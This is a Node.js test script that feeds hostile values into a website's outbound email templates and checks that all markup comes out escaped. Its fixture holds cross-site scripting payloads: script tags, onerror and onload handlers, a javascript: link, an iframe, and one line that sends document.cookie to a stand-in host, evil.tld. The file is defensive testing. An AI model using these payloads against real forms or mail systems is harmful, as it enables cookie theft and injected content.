// Renders every outbound email template with hostile visitor fields and fails
// if any raw markup survives. Runs in plain Node, no mail is sent.
//
//   node scripts/security/template-escape-check.mjs
import { register } from "node:module";

register(new URL("./alias-hooks.mjs", import.meta.url).href, import.meta.url);

const { templates } = await import(new URL("../../src/services/email/templates.ts", import.meta.url));

const xss = {
  fullName: `<script>alert(1)</script> "onmouseover="steal`,
  email: `<a href="javascript:alert(1)">click</a>@evil.example`,
  phone: "<img src=x onerror=alert(1)>",
  travelWindow: "</td></tr><tr><td>forged row",
  partySize: "<style>body{display:none}</style>",
  message: "line one\n<script>document.location='https://evil.tld?'+document.cookie</script>",
  startDate: "</td></tr></table><h1>FORGED</h1>",
  nationality: "<iframe src=https://evil.tld></iframe>",
  tier: "</style><script>x</script>",
  address: "<svg/onload=alert(1)>",
};

let failures = 0;
const checks = [];
function audit(label, html, expectEscapeMarker) {
  const raw = {
    scriptTag: /<script/i.test(html),
    imgOnerror: /<img src=x onerror/i.test(html),
    iframe: /<iframe/i.test(html),
    svgOnload: /<svg\/onload/i.test(html),
    styleTag: /<style>body/i.test(html),
    unescapedQuoteAttr: /onmouseover="steal/.test(html),
  };
  const escaped = html.includes("&lt;script&gt;");
  const clean = !Object.values(raw).some(Boolean);
  const ok = clean && (expectEscapeMarker ? escaped : true);
  if (!ok) failures += 1;
  checks.push([label, ok]);
  console.log(`${ok ? "PASS" : "FAIL"}  ${label.padEnd(20)} rawMarkup=${Object.values(raw).some(Boolean)} escapedMarkers=${escaped} length=${html.length}`);
  if (!clean) console.log("   residual:", Object.entries(raw).filter(([, v]) => v).map(([k]) => k).join(", "));
}

audit("contactInquiry", templates.contactInquiry(xss, "MIALE • ARUSHA"), true);
audit("bookingRequest", templates.bookingRequest(xss, "MIALE • ARUSHA"), true);
audit(
  "orderTicket",
  templates.orderTicket(
    { customerName: xss.fullName, email: xss.email, phone: xss.phone, address: xss.address, currency: "USD", totalPrice: 1234.5, items: [{ name: xss.fullName, quantity: 2, price: xss.nationality }] },
    "MIALE • ARUSHA"
  ),
  true
);
// The diagnostic template interpolates only the recipient address, so the
// payload never reaches a <script> position: the requirement is that nothing
// raw survives, and the address itself must come out entity-encoded.
const testMail = templates.test(xss.email);
audit("test", testMail, false);
console.log(`      recipient encoded in test template: ${testMail.includes("&lt;a href=") && !testMail.includes("<a href=\"javascript:")}`);

// The signature is admin-authored markup and stays raw on purpose.
const withSignature = templates.contactInquiry({ fullName: "Real Name", email: "a@b.example", message: "hi" }, "<b>MIALE</b> • ARUSHA");
console.log(`\nadmin signature markup preserved: ${withSignature.includes("<b>MIALE</b>")}`);

// Missing optional fields must not throw: a template that crashes on a sparse
// order is a failed ticket, not a security hole, but the route would 500.
for (const [label, args] of [
  ["orderTicket with no totalPrice/currency/email", [{ customerName: "A", items: [{ name: "B", quantity: 1, price: 2 }] }, "SIG"]],
  ["orderTicket with no items array", [{ customerName: "A", totalPrice: 10 }, "SIG"]],
]) {
  try {
    const out = templates.orderTicket(...args);
    console.log(`${label}: renders, ${out.length} bytes`);
  } catch (error) {
    failures += 1;
    console.log(`${label}: THREW ${error.message}`);
  }
}
const newline = templates.contactInquiry({ fullName: "A", email: "a@b.example", message: "keep\nmy\nline breaks" }, "SIG");
console.log(`visitor line breaks preserved as text: ${newline.includes("keep\nmy\nline breaks")} and pre-wrap present: ${newline.includes("pre-wrap")}`);

process.exit(failures ? 1 : 0);
